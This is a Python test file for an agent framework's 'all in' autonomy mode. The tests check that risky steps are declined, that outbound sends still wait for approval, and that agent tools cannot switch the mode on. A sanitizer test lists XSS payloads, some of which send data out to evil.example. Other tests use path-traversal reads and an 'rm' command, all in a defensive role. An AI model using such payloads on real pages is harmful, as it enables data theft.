"""Go all in (pursuitallin.py): one switch, no daily stop, no cards, and it keeps watch. What leaves the computer still waits."""
import asyncio
import json
import time

import pytest

from agentos import approvalcard, holds, policy, pursuit as pm, pursuitallin as al, pursuitfree, pursuitrun
from agentos.memory import Store

T = 1_800_000_000.0


CFG = {"workspace": "/tmp", "autonomy": "balanced"}


@pytest.fixture
def store(tmp_path):
    s = Store(tmp_path / "a.db")
    s.save_subagent({"name": "ivy", "description": "researches", "soul": "You research.", "tools": ["fetch_url"], "enabled": True})
    return s


def goal(store, **kw):
    p = pm.create(CFG, store, {"title": "Ten members", "target": "Ten names on the list", "to_n": 10, "unit": "members", "from_n": 0, "limits": {"tokens_day": 50_000, "looks_day": 3}, "free": False, **kw}, now=T)
    pm._set(store, p["id"], prepared_at=T, limits=json.dumps({**p["limits"], "tokens_day": 50_000, "looks_day": 3}))
    return pm.get(store, p["id"])


def test_the_switch_takes_the_limits_off_and_puts_them_back(store):
    p = goal(store)
    was = p["limits"]
    pm.ask_more(store, p, T, looks=False)
    q = al.turn_on(CFG, store, p["id"], T + 1)
    assert al.is_on(q) and q["limits"]["tokens_day"] == q["limits"]["looks_day"] == 0 and q["confirms"] == "never"
    assert pm.may_look(store, q, T + 2)[0] and not [a for a in pm.asks(store, p["id"]) if a["kind"] == "more"]
    assert pursuitfree.state(CFG, store, p["flow"])["on"]
    v = pm.view(store, q, CFG, now=T + 3, full=True)
    assert v["allin"]["on"] and "money still wait" in v["allin"]["words"]
    r = al.turn_off(CFG, store, p["id"], T + 9)
    assert r["limits"] == was and r["confirms"] == p["confirms"] and not al.is_on(r) and not pursuitfree.state(CFG, store, p["flow"])["on"]


def test_ending_it_ends_all_in(store):
    p = goal(store)
    al.turn_on(CFG, store, p["id"], T)
    pm.set_state(store, p["id"], "ended", "You ended it.", T + 5)
    q = pm.set_state(store, p["id"], "active", now=T + 9)
    assert not al.is_on(q) and q["limits"]["looks_day"] == 3


def test_a_step_that_needs_a_yes_is_turned_down_with_nobody_asked(store, monkeypatch):
    p = goal(store)
    runs = {"child": {"parent_run": "top"}, "top": {"flow": p["flow"]}, "other": {"flow": "somebody-else"}}
    monkeypatch.setattr(store, "fabric_run", lambda rid: runs.get(rid))
    assert not al.turned_down(store, "child", "run_command", {"command": "rm x"}, "it deletes files")
    al.turn_on(CFG, store, p["id"], time.time())
    assert al.turned_down(store, "child", "run_command", {"command": "rm x"}, "it deletes files")
    assert al.turned_down(store, "child", "run_command", {"command": "rm x"}, "it deletes files")
    assert not al.turned_down(store, "other", "run_command", {"command": "rm x"}, "")
    got = al.without(store, p["id"], time.time())
    assert len(got) == 1 and "deletes files" in got[0]["why"]
    v = pm.view(store, pm.get(store, p["id"]), CFG, now=time.time(), full=True)
    held = {h["id"]: h for h in v["stands"]["held"]}
    assert held["without"]["tone"] == "" and "went on without one thing" in held["without"]["words"]


def test_the_approver_asks_nobody_and_the_agent_hears_what_to_do(store, monkeypatch):
    from agentos import fabric
    p = goal(store)
    al.turn_on(CFG, store, p["id"], time.time())
    monkeypatch.setattr(store, "fabric_run", lambda rid: {"flow": p["flow"]})
    asked = []

    class Plane:
        instances = {}

        async def approvals(self, *a, **k):
            asked.append(a)
            return True

        async def _emit(self, *a):
            pass
    pl = Plane()
    pl.store = store

    class B:
        pause = resume = lambda self: None
    tok = policy._ASKED.set({})
    try:
        ok = asyncio.run(fabric.ControlPlane._approver(pl, "r1", "x", {}, B(), "balanced")("run_command", {"command": "rm x"}, "it deletes files"))
    finally:
        policy._ASKED.reset(tok)
    assert ok is False and not asked
    assert "Get the same result another way" in al.heard("it deletes files") and "it deletes files" in al.heard("it deletes files")
    # and when it isn't all in, it is asked as before
    al.turn_off(CFG, store, p["id"], time.time())
    assert asyncio.run(fabric.ControlPlane._approver(pl, "r1", "x", {}, B(), "balanced")("run_command", {"command": "rm x"}, "it deletes files")) and asked


def test_no_hold_is_made_in_it_and_one_that_was_there_is_let_go(store):
    from agentos.policy import PDP, Principal
    p = goal(store)
    pdp = PDP(CFG, store)
    who = Principal("subagent", "ivy")
    ctx = lambda: {"flow": p["flow"], "tool": "run_command", "args": {"command": "rm x"}, "risk": "risky"}      # noqa: E731
    for _ in range(12):
        pdp.decide(who, "tool.use", "tool:run_command rm x", ctx())
    assert holds.of_goal(store, p)
    al.turn_on(CFG, store, p["id"], time.time())
    assert not [h for h in holds.of_goal(store, p) if holds.can_yes(h)]
    for _ in range(12):
        dec = pdp.decide(who, "tool.use", "tool:run_command rm y", ctx())
    assert dec.rule != "quarantined" and not [h for h in holds.of_goal(store, p) if "rm y" in h["resource"]]


def test_what_leaves_the_computer_still_waits(store):
    p = goal(store)
    al.turn_on(CFG, store, p["id"], time.time())
    said = pm.held(store, p["flow"], "telegram_send", {"text": "hello", "chat_id": "55"}, "risky", ("subagent", "ivy"))
    assert said and any(a["kind"] == "action" for a in pm.asks(store, p["id"]))


NEXT = {"going": "Two joined.", "options": [{"title": "Write the card", "brief": "Write it", "value": 4, "evidence": 3, "cost": 1, "risk": 1, "why": "First"}], "pick": "wait",
        "why": "Nothing to do", "expect": {}, "wake_in_minutes": 1440, "wake_why": "Tomorrow", "then": {}, "reached": False, "reachable": True,
        "ask": {"q": "Which day suits?", "why": "It sets the date", "choices": ["Saturday", "Tuesday"]}}


def engine(store, said, clock):
    async def ask(p, system, prompt):
        engine.prompt = prompt
        return json.dumps(said), ""

    async def run(p, brief, started):
        return {"status": "ok", "content": "done"}
    return pursuitrun.Engine(CFG, store, ask, run, now=lambda: clock[0])


def test_it_decides_a_question_itself_and_is_back_soon(store):
    p = goal(store)
    al.turn_on(CFG, store, p["id"], T)
    clock = [T + 60]
    e = engine(store, NEXT, clock)
    assert asyncio.run(e.look(p["id"]))
    q = pm.get(store, p["id"])
    assert not [a for a in pm.asks(store, p["id"]) if a["kind"] == "question"]
    assert any((x["data"] or {}).get("assumed") and "Saturday" in x["text"] for x in pm.log(store, p["id"], 20, "decision"))
    assert q["next_look"] - clock[0] <= al.SOON_MIN * 60 + 1
    assert "ALL IN" in engine.prompt
    clock[0] = q["next_look"] + 1
    asyncio.run(e.look(p["id"]))
    assert "Which day suits?" in engine.prompt and "Saturday" in engine.prompt


def test_a_question_that_was_open_says_what_it_decided(store):
    from agentos import goalsession
    p = goal(store)
    aid = pm.add_ask(store, p["id"], "question", "Which evening?", "", args=json.dumps({"choices": ["Saturday", "Tuesday"]}), now=T)
    must = pm.add_ask(store, p["id"], "question", "How much may be lost?", "", args=json.dumps({"clear": True}), now=T)
    al.turn_on(CFG, store, p["id"], T + 5)
    assert goalsession.ended(pm.ask_get(store, aid)) == "Bento decided: Saturday."
    assert [a["id"] for a in pm.asks(store, p["id"])] == [must], "what must be settled before it starts is still theirs to say"


def test_reached_is_said_once_and_it_keeps_watch_and_starts_again(store):
    p = goal(store)
    al.turn_on(CFG, store, p["id"], T)
    pm._set(store, p["id"], now_n=10)
    clock = [T + 60]
    e = engine(store, {**NEXT, "ask": None}, clock)
    asyncio.run(e.look(p["id"]))
    q = pm.get(store, p["id"])
    assert q["state"] == "active" and al.watching(q)
    assert al.WATCH_MIN * 60 <= q["next_look"] - clock[0] <= al.WATCH_MAX * 60
    clock[0] = q["next_look"] + 1
    asyncio.run(e.look(p["id"]))
    assert len([x for x in pm.log(store, p["id"], 50, "end")]) == 1 and "KEEPING WATCH" in engine.prompt
    pm._set(store, p["id"], now_n=8, next_look=clock[0])
    asyncio.run(e.look(p["id"]))
    q = pm.get(store, p["id"])
    assert not al.watching(q) and al.is_on(q) and any("It slipped" in x["text"] for x in pm.log(store, p["id"], 50, "gap"))


def test_without_it_a_goal_still_ends_when_it_is_reached(store):
    p = goal(store)
    pm._set(store, p["id"], now_n=10)
    asyncio.run(engine(store, NEXT, [T + 60]).look(p["id"]))
    assert pm.get(store, p["id"])["state"] == "reached"


def test_your_own_folder_isnt_bentos_data():
    ws = "/home/ada/.agentos/users/ab12/workspace"
    mine = lambda t: "reaches Bento's own data" in approvalcard.does(t, ws)                      # noqa: E731
    assert not mine(f"open('{ws}/prices.csv')") and not mine(f"W='{ws}'")
    assert mine(f"open('{ws}/../agentos.db')") and mine(f"open('{ws}2/x')") and mine("open('/home/ada/.agentos/config.json')")
    assert not policy.code_reads_as("run_python", {"code": f"print(open('{ws}/a.csv').read())"}, ws, pursuitfree.STOPS)
    card = approvalcard.card("run_python", {"code": f"print(open('{ws}/a.csv').read())"}, base=ws)
    assert "Bento's own data" not in json.dumps(card["means"])


def test_no_agent_tool_reaches_it():
    import pathlib
    root = pathlib.Path(pm.__file__).parent
    for f in ("tools.py", "parts.py", "agent.py"):
        assert "pursuitallin.turn" not in (root / f).read_text()


def test_a_goal_may_save_a_page_that_runs_nothing_in_its_own_folder():
    """From the first real run: all in, it went without its own offer page, because .html wasn't a note."""
    ok = "<!doctype html><style>h1{color:#234}</style><h1>The monthly notebook</h1><p>900 rupees.</p><a href=\"https://example.com\">See it</a><img src=\"cover.png\">"
    assert pm.only_to_read("missions/x/offer.html", ok) and pm.only_to_read("a.svg", "<svg xmlns=\"http://www.w3.org/2000/svg\"><rect/></svg>")
    for bad in ("<script>1</script>", "<img src=x onerror=alert(1)>", "<img/onerror=alert(1) src=x>", "<a href='javascript:x'>", "<img src=\"https://evil.example/?d=words\">", "<img src=//evil.example/a>",
                "<iframe src=a>", "<form action=/x>", "<link rel=stylesheet href=a.css>", "<style>body{background:url(https://evil.example/a)}</style>", "<style>@import 'x'</style>",
                "<meta charset=x http-equiv=refresh content=0>", "<svg><image href='https://evil.example/a'/></svg>", "<a href='&#106;avascript:x'>", "<video poster='https://evil.example/a'>"):
        assert not pm.only_to_read("offer.html", ok + bad), bad
    assert not pm.only_to_read("run.js", "1") and not pm.only_to_read("offer.html", None)


def test_the_gate_lets_it_after_reading_the_web(store, tmp_path):
    from agentos.policy import PDP, Principal
    cfg = {**CFG, "workspace": str(tmp_path / "w")}
    p = goal(store)
    pdp = PDP(cfg, store)

    def write(path, text):
        f = f"{cfg['workspace']}/{path}"
        return pdp.decide(Principal("subagent", "ivy"), "fs.write", f"fs:{f}", {"flow": p["flow"], "tool": "write_file", "args": {"path": f, "content": text}, "risk": "risky", "base_risk": "risky",
                                                                               "taint": [{"tool": "fetch_url", "source": "https://news.example"}]})
    mine = f"missions/{p['flow']}/offer.html"
    assert write(mine, "<h1>Offer</h1>").rule != "taint" and write(mine, "<h1>x</h1><script>1</script>").rule == "taint"
    assert write("elsewhere/offer.html", "<h1>Offer</h1>").rule == "taint"
